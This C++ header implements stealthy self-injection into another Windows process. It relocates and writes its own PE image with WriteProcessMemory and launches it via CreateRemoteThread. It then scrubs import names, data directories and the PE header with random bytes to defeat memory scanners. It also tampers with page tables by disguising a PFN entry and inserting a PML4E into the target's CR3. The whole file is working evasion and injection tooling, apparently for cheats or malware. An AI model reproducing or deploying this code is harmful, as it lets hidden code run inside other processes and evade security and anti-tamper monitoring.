#pragma once

#include "WEC.hpp"
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <thread>

namespace wec {
	namespace utils {


		struct region_range { uintptr_t begin; uintptr_t end; };

		using migrate_fn = void(*)(WEC*, HANDLE);

		struct migrate_context {
			HANDLE     event;           // Duplicated event for parent<->child sync
			WEC* wec;             // Child's WEC copy (VirtualAllocEx'd in child)
			migrate_fn fn;              // Relocated user function pointer
			uintptr_t  base;            // Child's image base
			uintptr_t  image_size;
			uintptr_t  original_base;   // Parent's image base
		};


		// ═══════════════════════════════════════════════════════════════════════════
		// CRT helpers — run TLS callbacks and C++ initializers in relocated image
		// ═══════════════════════════════════════════════════════════════════════════

		using PVFV = void(__cdecl*)(void);
		using TLSCB = void(NTAPI*)(PVOID, DWORD, PVOID);

		extern "C" {
			extern void* __xc_a[];
			extern void* __xc_z[];
			extern void* __xp_a[];
			extern void* __xp_z[];
			extern void* __xt_a[];
			extern void* __xt_z[];
			extern void* __xl_a[];
			extern void* __xl_z[];
		}

		using PVFV = void(__cdecl*)(void);
		using TLSCB = void (NTAPI*)(PVOID, DWORD, PVOID);

		static void run_cxx_initializers() {
			for (PVFV* p = (PVFV*)__xc_a; p < (PVFV*)__xc_z; ++p)
				if (*p) (**p)();
		}




		// ═══════════════════════════════════════════════════════════════════════════
		// find_contiguous_image_region — VirtualQuery walk from anchor
		// ═══════════════════════════════════════════════════════════════════════════

		static region_range find_contiguous_image_region() {
			uintptr_t anchor = (uintptr_t)&find_contiguous_image_region;

			MEMORY_BASIC_INFORMATION mbi{};
			if (!VirtualQuery((void*)anchor, &mbi, sizeof(mbi)))
				return { 0, 0 };

			uintptr_t alloc_base = (uintptr_t)mbi.AllocationBase;

			// Fast path: PE header at allocation base — use SizeOfImage directly
			auto* dos = (IMAGE_DOS_HEADER*)alloc_base;
			if (dos->e_magic == IMAGE_DOS_SIGNATURE) {
				auto* nt = (IMAGE_NT_HEADERS*)((uint8_t*)alloc_base + dos->e_lfanew);
				if (nt->Signature == IMAGE_NT_SIGNATURE && nt->OptionalHeader.SizeOfImage > 0) {
					return { alloc_base, alloc_base + nt->OptionalHeader.SizeOfImage };
				}
			}

			// Fallback: walk but stay within the same VirtualAlloc
			uintptr_t page = anchor & ~0xFFFull;

			uintptr_t lo = page;
			while (lo > 0x10000) {
				MEMORY_BASIC_INFORMATION q{};
				if (!VirtualQuery((void*)(lo - 0x1000), &q, sizeof(q)))
					break;
				if (q.State != MEM_COMMIT)
					break;
				if ((uintptr_t)q.AllocationBase != alloc_base)
					break;
				if (!(q.Protect & (PAGE_READONLY | PAGE_READWRITE | PAGE_EXECUTE |
					PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE | PAGE_EXECUTE_WRITECOPY |
					PAGE_WRITECOPY)))
					break;
				lo = (uintptr_t)q.BaseAddress;
			}

			uintptr_t hi = page + 0x1000;
			while (true) {
				MEMORY_BASIC_INFORMATION q{};
				if (!VirtualQuery((void*)hi, &q, sizeof(q)))
					break;
				if (q.State != MEM_COMMIT)
					break;
				if ((uintptr_t)q.AllocationBase != alloc_base)
					break;
				if (!(q.Protect & (PAGE_READONLY | PAGE_READWRITE | PAGE_EXECUTE |
					PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE | PAGE_EXECUTE_WRITECOPY |
					PAGE_WRITECOPY)))
					break;
				hi = (uintptr_t)q.BaseAddress + q.RegionSize;
			}

			return { lo, hi };
		}


		// ═══════════════════════════════════════════════════════════════════════════
		// relocate_image — apply PE base relocations
		// ═══════════════════════════════════════════════════════════════════════════

		static bool relocate_image(void* image, size_t size, uintptr_t old_base, uintptr_t new_base) {
			if (old_base == new_base) return true;

			auto* dos = (IMAGE_DOS_HEADER*)image;
			if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
			if ((uintptr_t)dos->e_lfanew >= size) return false;

			auto* nt = (IMAGE_NT_HEADERS*)((uint8_t*)image + dos->e_lfanew);
			if (nt->Signature != IMAGE_NT_SIGNATURE) return false;
			if (nt->OptionalHeader.NumberOfRvaAndSizes <= IMAGE_DIRECTORY_ENTRY_BASERELOC) return false;

			auto& dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
			if (!dir.VirtualAddress || !dir.Size) return false;
			if ((uintptr_t)dir.VirtualAddress >= size) return false;
			if ((uintptr_t)dir.VirtualAddress + dir.Size > size) return false;

			intptr_t delta = (intptr_t)(new_base - old_base);
			auto* block = (IMAGE_BASE_RELOCATION*)((uint8_t*)image + dir.VirtualAddress);
			auto* end = (IMAGE_BASE_RELOCATION*)((uint8_t*)block + dir.Size);

			while (block < end && block->SizeOfBlock >= sizeof(IMAGE_BASE_RELOCATION)) {
				uint32_t count = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
				auto* entries = (WORD*)((uint8_t*)block + sizeof(IMAGE_BASE_RELOCATION));

				for (uint32_t i = 0; i < count; i++) {
					uint16_t type = entries[i] >> 12;
					uint16_t offset = entries[i] & 0xFFF;
					uint8_t* target = (uint8_t*)image + block->VirtualAddress + offset;

					if ((uintptr_t)(target - (uint8_t*)image) >= size) continue;

					switch (type) {
					case IMAGE_REL_BASED_ABSOLUTE: break;
					case IMAGE_REL_BASED_DIR64:
						*(uint64_t*)target += delta;
						break;
					case IMAGE_REL_BASED_HIGHLOW:
						*(uint32_t*)target += (uint32_t)delta;
						break;
					case IMAGE_REL_BASED_HIGH:
						*(uint16_t*)target += (uint16_t)(delta >> 16);
						break;
					case IMAGE_REL_BASED_LOW:
						*(uint16_t*)target += (uint16_t)delta;
						break;
					default:
						return false;
					}
				}

				block = (IMAGE_BASE_RELOCATION*)((uint8_t*)block + block->SizeOfBlock);
			}

			nt->OptionalHeader.ImageBase = new_base;
			return true;
		}


		void memfill_rnd(void* buffer, size_t size) {
			if (!buffer || size == 0) return;

			unsigned char* buf = (unsigned char*)buffer;

			srand((unsigned int)time(NULL));

			for (size_t i = 0; i < size - 1; i++) {
				unsigned char r;
				do {
					r = (unsigned char)(rand() & 0xFF);
				} while (r == 0x00);
				buf[i] = r;
			}

			buf[size - 1] = 0x00;
		}

		// ═══════════════════════════════════════════════════════════════════════════
		// trampoline_entry — child-side (CreateRemoteThread target)
		// ═══════════════════════════════════════════════════════════════════════════

		static DWORD WINAPI trampoline_entry(void* param) {
			auto* ctx = (migrate_context*)param;

			Sleep(1000);
			SetEvent(ctx->event);
			Sleep(1000);

			WaitForSingleObject(ctx->event, INFINITE);

			// ── 6. CRT DLLs + dependencies ──
			LoadLibraryW(L"vcruntime140.dll");
			LoadLibraryW(L"msvcp140.dll");
			LoadLibraryW(L"ucrtbase.dll");
			LoadLibraryW(L"dnsapi.dll");
			LoadLibraryW(L"version.dll");
			LoadLibraryW(L"shell32.dll");
			LoadLibraryW(L"wevtapi.dll");
			LoadLibraryW(L"psapi.dll");
			LoadLibraryW(L"advapi32.dll");
			LoadLibraryW(L"d3d11.dll");
			LoadLibraryW(L"dxgi.dll");
			LoadLibraryW(L"shcore.dll");
			LoadLibraryW(L"gdi32.dll");
			LoadLibraryW(L"dwmapi.dll");
			LoadLibraryW(L"winhttp.dll");
			LoadLibraryW(L"shlwapi.dll");
			LoadLibraryW(L"dwrite.dll");
			LoadLibraryW(L"setupapi.dll");
			LoadLibraryW(L"cfgmgr32.dll");
			LoadLibraryW(L"dcomp.dll");
			LoadLibraryW(L"windowscodecs.dll");
			LoadLibraryW(L"user32.dll");
			LoadLibraryW(L"shell32.dll");


			// ── 7. User function ──
			ctx->wec->shcore_offset_shared = wec::load_offset_shcore_shared_memory(&ctx->wec->local_shared_memory);
			
			//Required


			// Save per-page protections across the entire image
			struct PageProt {
				PVOID  base;
				SIZE_T size;
				DWORD  protect;
			};
			
			static constexpr int MAX_PAGE_PROTS = 512;
			PageProt savedProts[MAX_PAGE_PROTS];
			int savedProtCount = 0;
			{
				MEMORY_BASIC_INFORMATION mbi = {};
				auto regionStart = reinterpret_cast<BYTE*>(ctx->base);
				auto regionEnd = regionStart + ctx->image_size;
				auto addr = regionStart;

				while (addr < regionEnd && savedProtCount < MAX_PAGE_PROTS) {
					if (VirtualQuery(addr, &mbi, sizeof(mbi)) == 0)
						break;

					savedProts[savedProtCount++] = { mbi.BaseAddress, mbi.RegionSize, mbi.Protect };

					addr = reinterpret_cast<BYTE*>(mbi.BaseAddress) + mbi.RegionSize;
				}
			}
			
			DWORD oldProt;
			VirtualProtect((void*)ctx->base, ctx->image_size, PAGE_EXECUTE_READWRITE, &oldProt);

			{
				auto base = ctx->base;
				auto dos_header = reinterpret_cast<PIMAGE_DOS_HEADER>(base);
				auto nt_headers = reinterpret_cast<PIMAGE_NT_HEADERS>(reinterpret_cast<BYTE*>(base) + dos_header->e_lfanew);
				auto optional_header = &nt_headers->OptionalHeader;


				// First, save the import directory info before we clear the headers
				DWORD import_rva = optional_header->DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress;
				DWORD import_size = optional_header->DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].Size;

				// Now use the saved RVA values to access imports
				if (import_rva != 0 && import_size > 0) {
					auto import_desc = reinterpret_cast<PIMAGE_IMPORT_DESCRIPTOR>(
						reinterpret_cast<BYTE*>(base) + import_rva);


					// Calculate number of descriptors based on size
					size_t max_descriptors = import_size / sizeof(IMAGE_IMPORT_DESCRIPTOR);

					// Iterate through all import descriptors
					for (size_t i = 0; i < max_descriptors; i++) {
						if (import_desc[i].Name == 0 &&
							import_desc[i].FirstThunk == 0 &&
							import_desc[i].OriginalFirstThunk == 0) {
							// Empty descriptor, likely the end
							continue;
						}


						// Clear DLL name
						if (import_desc[i].Name) {
							char* dll_name = reinterpret_cast<char*>(
								reinterpret_cast<BYTE*>(base) + import_desc[i].Name);

							// Check if the pointer is valid (within module bounds)
							if (reinterpret_cast<BYTE*>(dll_name) >= reinterpret_cast<BYTE*>(base) &&
								reinterpret_cast<BYTE*>(dll_name) < reinterpret_cast<BYTE*>(base) + optional_header->SizeOfImage) {


								char dll_name_copy[256] = { 0 };
								strncpy_s(dll_name_copy, dll_name, sizeof(dll_name_copy) - 1);

								size_t len = strlen(dll_name);
								if (len > 0 && len < 1024) { // Sanity check

									memfill_rnd(dll_name, len);

								}
							}
						}

						// Process OriginalFirstThunk (import name table) - contains function names
						if (import_desc[i].OriginalFirstThunk) {
							auto thunk = reinterpret_cast<PIMAGE_THUNK_DATA>(
								reinterpret_cast<BYTE*>(base) + import_desc[i].OriginalFirstThunk);

							while (thunk->u1.AddressOfData != 0) {
								// Check if it's imported by name (not by ordinal)
								if (!IMAGE_SNAP_BY_ORDINAL(thunk->u1.Ordinal)) {
									DWORD name_rva = thunk->u1.AddressOfData;
									auto import_by_name = reinterpret_cast<PIMAGE_IMPORT_BY_NAME>(
										reinterpret_cast<BYTE*>(base) + name_rva);

									// Clear the function name
									if (import_by_name->Name[0] != 0) {

										char func_name_copy[256] = { 0 };
										strncpy_s(func_name_copy, import_by_name->Name, sizeof(func_name_copy) - 1);

										size_t len = strlen(import_by_name->Name);
										if (len > 0 && len < 1024) { // Sanity check
											memfill_rnd(import_by_name->Name, len);
										}
									}
								}
								thunk++;
							}

						}

					}

				}
				else {

				}


				// Wipe OriginalFirstThunk arrays (ILT/INT entries — resolved, no longer needed)
				if (import_rva != 0 && import_size > 0) {
					auto import_desc2 = reinterpret_cast<PIMAGE_IMPORT_DESCRIPTOR>(
						reinterpret_cast<BYTE*>(base) + import_rva);
					size_t max_desc2 = import_size / sizeof(IMAGE_IMPORT_DESCRIPTOR);
					for (size_t i = 0; i < max_desc2; i++) {
						if (!import_desc2[i].OriginalFirstThunk) continue;
						auto thunk = reinterpret_cast<PIMAGE_THUNK_DATA>(
							reinterpret_cast<BYTE*>(base) + import_desc2[i].OriginalFirstThunk);
						while (thunk->u1.AddressOfData != 0) {
							if (!IMAGE_SNAP_BY_ORDINAL(thunk->u1.Ordinal)) {
								DWORD rva = (DWORD)thunk->u1.AddressOfData;
								auto hint_name = reinterpret_cast<PIMAGE_IMPORT_BY_NAME>(
									reinterpret_cast<BYTE*>(base) + rva);
								memfill_rnd(hint_name, sizeof(IMAGE_IMPORT_BY_NAME) + 64);
							}
							thunk->u1.AddressOfData = 0;
							thunk++;
						}
					}
				}

				// Wipe data directories
				const int dirs_to_wipe[] = {
					IMAGE_DIRECTORY_ENTRY_SECURITY,
					IMAGE_DIRECTORY_ENTRY_BASERELOC,
					IMAGE_DIRECTORY_ENTRY_DEBUG,
					IMAGE_DIRECTORY_ENTRY_IMPORT,
					IMAGE_DIRECTORY_ENTRY_EXPORT,
					IMAGE_DIRECTORY_ENTRY_ARCHITECTURE,
					IMAGE_DIRECTORY_ENTRY_GLOBALPTR,
					IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG,
					IMAGE_DIRECTORY_ENTRY_BOUND_IMPORT,
					IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT,
					IMAGE_DIRECTORY_ENTRY_COM_DESCRIPTOR
				};

				for (int dir_index : dirs_to_wipe) {
					auto& dir = optional_header->DataDirectory[dir_index];
					if (dir.VirtualAddress != 0 && dir.Size > 0) {
						auto dir_start = reinterpret_cast<BYTE*>(base) + dir.VirtualAddress;
						memfill_rnd(dir_start, dir.Size);
					}
				}

				// Wipe entire sections that are purely structural (not needed at runtime)
				{
					auto* sec = IMAGE_FIRST_SECTION(nt_headers);
					for (WORD si = 0; si < nt_headers->FileHeader.NumberOfSections; si++) {
						char name[9] = {};
						memcpy(name, sec[si].Name, 8);
						DWORD va = sec[si].VirtualAddress;
						DWORD vs = sec[si].Misc.VirtualSize;
						if (!va || !vs) continue;
						auto* start = reinterpret_cast<BYTE*>(base) + va;

						// .pdata — exception/unwind tables (not needed: /EHs- /fno-unwind-tables)
						if (strncmp(name, ".pdata", 6) == 0) {
							memfill_rnd(start, vs);
							continue;
						}
						// .reloc — base relocations (already applied, wiped via data dir but section may be larger)
						if (strncmp(name, ".reloc", 6) == 0) {
							memfill_rnd(start, vs);
							continue;
						}
						// .gfids / .giats / .gehcont — CFG tables (not needed: /guard:ehcont-)
						if (name[0] == '.' && (name[1] == 'g')) {
							memfill_rnd(start, vs);
							continue;
						}
					}
				}

				// Wipe PE header + section table (must be last — we read from it above)
				memfill_rnd((void*)base, 0x1000);
				{
					DWORD tmp = 0;
					for (int _i = 0; _i < savedProtCount; _i++) {
						VirtualProtect(savedProts[_i].base, savedProts[_i].size, savedProts[_i].protect, &tmp);
					}
					// Header page → PAGE_NOACCESS (no reason for anything to read it)
					VirtualProtect((void*)base, 0x1000, PAGE_NOACCESS, &tmp);
				}
			}

			
			run_cxx_initializers();

			std::thread([&] {

				ctx->fn(ctx->wec, ctx->event);
				}).detach();

			Sleep(500);
			return 0;
		}


		// ═══════════════════════════════════════════════════════════════════════════
		// migrate — parent-side orchestrator
		// ═══════════════════════════════════════════════════════════════════════════
		static bool has_lock_memory_privilege() {
			// Check thread token first, fall back to process token
			HANDLE token = NULL;
			if (!OpenThreadToken(GetCurrentThread(), TOKEN_QUERY, FALSE, &token))
				OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token);

			if (!token) {
					return false;
			}

			LUID luid = {};
			LookupPrivilegeValue(NULL, L"SeLockMemoryPrivilege", &luid);

			// Query all privileges on the token
			DWORD size = 0;
			GetTokenInformation(token, TokenPrivileges, NULL, 0, &size);
			auto* privs = (TOKEN_PRIVILEGES*)malloc(size);
			GetTokenInformation(token, TokenPrivileges, privs, size, &size);

			for (DWORD i = 0; i < privs->PrivilegeCount; i++) {
				if (privs->Privileges[i].Luid.LowPart == luid.LowPart &&
					privs->Privileges[i].Luid.HighPart == luid.HighPart) {
					DWORD attrs = privs->Privileges[i].Attributes;

					CloseHandle(token);
					return (attrs & SE_PRIVILEGE_ENABLED) != 0;
				}
			}

			CloseHandle(token);
			return false;
		}


		__attribute__((noinline)) static HANDLE migrate(WEC& wec, HANDLE child_handle, uint64_t child_pid,
			migrate_fn fn)
		{
			wec.init_pfn_checker();

			// ── 1. Find our image region ──
			auto region = find_contiguous_image_region();
			size_t image_size = region.end - region.begin;
			uintptr_t original_base = region.begin;

			if (!original_base || !image_size ||
				((IMAGE_DOS_HEADER*)original_base)->e_magic != IMAGE_DOS_SIGNATURE) {
				printf("[!] E1\n");
				return 0;
			}

			// ── 2. Allocate in child ──
			// Allocate as NOACCESS — no permissions until explicitly granted
			void* child_rwx = VirtualAllocEx(child_handle, NULL, image_size,
				MEM_COMMIT | MEM_RESERVE, PAGE_NOACCESS);
			void* child_wec = VirtualAllocEx(child_handle, NULL, sizeof(WEC),
				MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
			void* child_ctx = VirtualAllocEx(child_handle, NULL, sizeof(migrate_context),
				MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

			WEC::acquire_lock_memory_privilege();
			has_lock_memory_privilege();

			void* child_pdptes = WEC::alloc_nonpaged_64k(child_handle);

			WEC::release_lock_memory_privilege();

			// Helper to free all child allocations
			auto free_child_allocs = [&]() {
				if (child_rwx)    VirtualFreeEx(child_handle, child_rwx, 0, MEM_RELEASE);
				if (child_wec)    VirtualFreeEx(child_handle, child_wec, 0, MEM_RELEASE);
				if (child_ctx)    VirtualFreeEx(child_handle, child_ctx, 0, MEM_RELEASE);
				if (child_pdptes) VirtualFreeEx(child_handle, child_pdptes, 0, MEM_RELEASE);
				};

			if (!child_rwx || !child_wec || !child_ctx || !child_pdptes) {
				printf("[!] E2\n");
				free_child_allocs();
				return 0;
			}

			// ── 3. Copy image to heap, relocate for child base ──
			auto* mirror = (uint8_t*)malloc(image_size);
			if (!mirror) {
				printf("[!] E3\n");
				free_child_allocs();
				return 0;
			}
			memcpy(mirror, (void*)original_base, image_size);

			if (!relocate_image(mirror, image_size, original_base, (uintptr_t)child_rwx)) {
				free(mirror);
				free_child_allocs();
				return 0;
			}
			// ── 4. Make writable, write image, then lock down ──
			{
				DWORD old_prot = 0;
				VirtualProtectEx(child_handle, child_rwx, image_size, PAGE_READWRITE, &old_prot);
			}
			SIZE_T written = 0;
			if (!WriteProcessMemory(child_handle, child_rwx, mirror, image_size, &written)) {
				printf("[!] E4\n");
				free(mirror);
				free_child_allocs();
				return 0;
			}
			free(mirror);

			// ── 5. Apply per-section protections (revokes the blanket RW) ──
			{
				auto* dos = (IMAGE_DOS_HEADER*)original_base;
				auto* nt = (IMAGE_NT_HEADERS*)((uint8_t*)original_base + dos->e_lfanew);
				auto* sec = IMAGE_FIRST_SECTION(nt);
				for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
					DWORD prot = PAGE_READONLY;
					DWORD ch = sec[i].Characteristics;
					bool exec = !!(ch & IMAGE_SCN_MEM_EXECUTE);
					bool write = !!(ch & IMAGE_SCN_MEM_WRITE);
					bool read = !!(ch & IMAGE_SCN_MEM_READ);

					if (exec && write)      prot = PAGE_EXECUTE_READWRITE;
					else if (exec && read)  prot = PAGE_EXECUTE_READ;
					else if (exec)          prot = PAGE_EXECUTE;
					else if (write && read) prot = PAGE_READWRITE;
					else if (write)         prot = PAGE_READWRITE;
					else if (read)          prot = PAGE_READONLY;

					DWORD old_prot = 0;
					VirtualProtectEx(child_handle,
						(uint8_t*)child_rwx + sec[i].VirtualAddress,
						sec[i].Misc.VirtualSize, prot, &old_prot);
				}
				// PE header page — no longer needed after sections are set up
				DWORD old_hdr_prot = 0;
				VirtualProtectEx(child_handle, child_rwx, 0x1000, PAGE_READONLY, &old_hdr_prot);
			}

			// ── 6. Prepare WEC copy ──
			// Raw buffer — must NOT trigger WEC constructor (does impersonation, gadget scan, etc.)
			alignas(alignof(WEC)) uint8_t wec_buf[sizeof(WEC)]{};
			auto* wec_copy = reinterpret_cast<WEC*>(wec_buf);
			memcpy((PVOID)wec_copy, &wec, sizeof(WEC));
			wec_copy->dtb = wec.get_process_dtb(child_pid);
			wec_copy->pdptes = (pdpte_1gb_64*)(uintptr_t)child_pdptes;
			memset(wec_copy->cached_dirbase, 0, sizeof(wec_copy->cached_dirbase));

			if (!wec_copy->dtb) {
				printf("[!] E5\n");
				free_child_allocs();
				return 0;
			}

			// ── 7. Write parent's pdptes content into child ──
			// pdptes content is all zeros at this point (child hasn't enabled hyperspace yet)
			// but the allocation itself is what matters — child will VirtualLock it
			{
				uint8_t zeros[0x1000]{};
				WriteProcessMemory(child_handle, child_pdptes, zeros, 0x1000, &written);
			}

			// ── 8. Write initial WEC copy (child needs pdptes pointer for VirtualLock) ──
			WriteProcessMemory(child_handle, child_wec, wec_copy, sizeof(WEC), &written);

			// ── 9. Create event, duplicate into child ──
			HANDLE parent_event = CreateEventW(NULL, FALSE, FALSE, NULL); // auto-reset
			if (!parent_event) {
				printf("[!] E6\n");
				free_child_allocs();
				return 0;
			}

			HANDLE child_event = NULL;
			if (!DuplicateHandle(GetCurrentProcess(), parent_event,
				child_handle, &child_event, 0, FALSE, DUPLICATE_SAME_ACCESS))
			{
				printf("[!] E7\n");
				CloseHandle(parent_event);
				free_child_allocs();
				return 0;
			}

			// ── 10. Build and write migrate_context ──
			migrate_context mc{};
			mc.event = child_event;
			mc.wec = (WEC*)(uintptr_t)child_wec;
			mc.fn = (migrate_fn)((uintptr_t)fn - original_base + (uintptr_t)child_rwx);
			mc.base = (uintptr_t)child_rwx;
			mc.image_size = image_size;
			mc.original_base = original_base;

			WriteProcessMemory(child_handle, child_ctx, &mc, sizeof(mc), &written);

			// ── 11. CreateRemoteThread → trampoline ──
			uintptr_t tramp_offset = (uintptr_t)&trampoline_entry - original_base;
			HANDLE remote_thread = CreateRemoteThread(child_handle, NULL, 0,
				(LPTHREAD_START_ROUTINE)((uintptr_t)child_rwx + tramp_offset),
				child_ctx, 0, NULL);

			if (!remote_thread) {
				printf("[!] E8\n");
				CloseHandle(parent_event);
				free_child_allocs();
				return 0;
			}

			// ── NOTE: After this point the child thread is running.
			//    On failure we must terminate it before freeing child memory. ──

			// ── 12. Wait for child to VirtualLock pdptes ──
			WaitForSingleObject(parent_event, INFINITE);

			// Helper for post-thread error cleanup
			auto fail_after_thread = [&]() {
				TerminateThread(remote_thread, 1);
				CloseHandle(remote_thread);
				CloseHandle(parent_event);
				free_child_allocs();
				};

			// ── 13. Install hyperspace for child ──

			wec.enable_hyperspace();
			if (!wec.hyperspace_access_ready()) {
				printf("[!] E9-access\n");
				fail_after_thread();
				return 0;
			}

			// Resolve child pdptes physical address
			uint64_t child_pdptes_hva = wec.hvtop((uint64_t)(uintptr_t)child_pdptes, wec_copy->dtb);
			if (!child_pdptes_hva) {
				printf("[!] E9\n");
				wec.disable_hyperspace();
				fail_after_thread();
				return 0;
			}

			uint64_t child_pdptes_phys = child_pdptes_hva - wec.hyperspace_ptr;

			// Disguise child pdptes PFN as page table in PFN database —
			// stamps MMPFN fields (PageLocation, Priority, ShareCount, RefCount, etc.)
			// to match a real page table page, derived dynamically from system_dtb/own dtb.
			// Backup goes into wec_copy so the child can undisguise on its own destroy.
			wec_copy->pdptes_phys = child_pdptes_phys;
			wec_copy->pdptes_disguised = wec.disguise_pfn_as_pagetable(
				child_pdptes_phys, wec_copy->pdptes_original_mmpfn);

			// Validate child CR3 page is safe to read via PFN, then scan for empty slot
			if (!wec.is_phys_safe(wec_copy->dtb)) {
				printf("[!] E10\n");
				wec.disable_hyperspace();
				fail_after_thread();
				return 0;
			}

			uint64_t child_cr3_hva = wec.hyperspace_ptr + wec_copy->dtb;
			uint64_t child_slot = 0;

			for (unsigned int i = 250; i < 256; i++) {
				uint64_t entry = *(uint64_t*)(child_cr3_hva + i * 8);
				if (!entry) {
					child_slot = i;
					break;
				}
			}

			if (!child_slot) {
				printf("[!] E11\n");
				wec.disable_hyperspace();
				fail_after_thread();
				return 0;
			}

			// Copy parent's PML4E as template (carries OS-set bits: accessed, cache, etc.)
			uint64_t parent_pml4e_val = *(uint64_t*)(wec.hyperspace_ptr + wec.dtb + wec.pml4e_entry_index * 8);
			pml4e_64 new_pml4e{};
			memcpy(&new_pml4e, &parent_pml4e_val, sizeof(new_pml4e));
			new_pml4e.supervisor = 1;
			new_pml4e.page_frame_number = child_pdptes_phys >> 12;
			new_pml4e.execute_disable = 1;

			uint64_t pml4e_val = 0;
			memcpy(&pml4e_val, &new_pml4e, sizeof(pml4e_val));

			// Write PML4E into child's CR3
			*(uint64_t*)(child_cr3_hva + child_slot * 8) = pml4e_val;

			wec.disable_hyperspace();

			// ── 14. Update WEC copy with final hyperspace info ──
			wec_copy->pml4e_entry_index = child_slot;
			wec_copy->hyperspace_ptr = canonicalize_address(child_slot << 39);
			wec_copy->status = hyperspace_status::ready;

			// ── 15. Write final WEC to child ──
			WriteProcessMemory(child_handle, child_wec, wec_copy, sizeof(WEC), &written);

			// ── 16. Signal child: PML4E installed, final WEC written ──

			// ── 17. Parent cleanup ──
			CloseHandle(remote_thread);
			SetEvent(parent_event);
			Sleep(1000);
			return parent_event;
		}

	}
} // namespace wec::utils
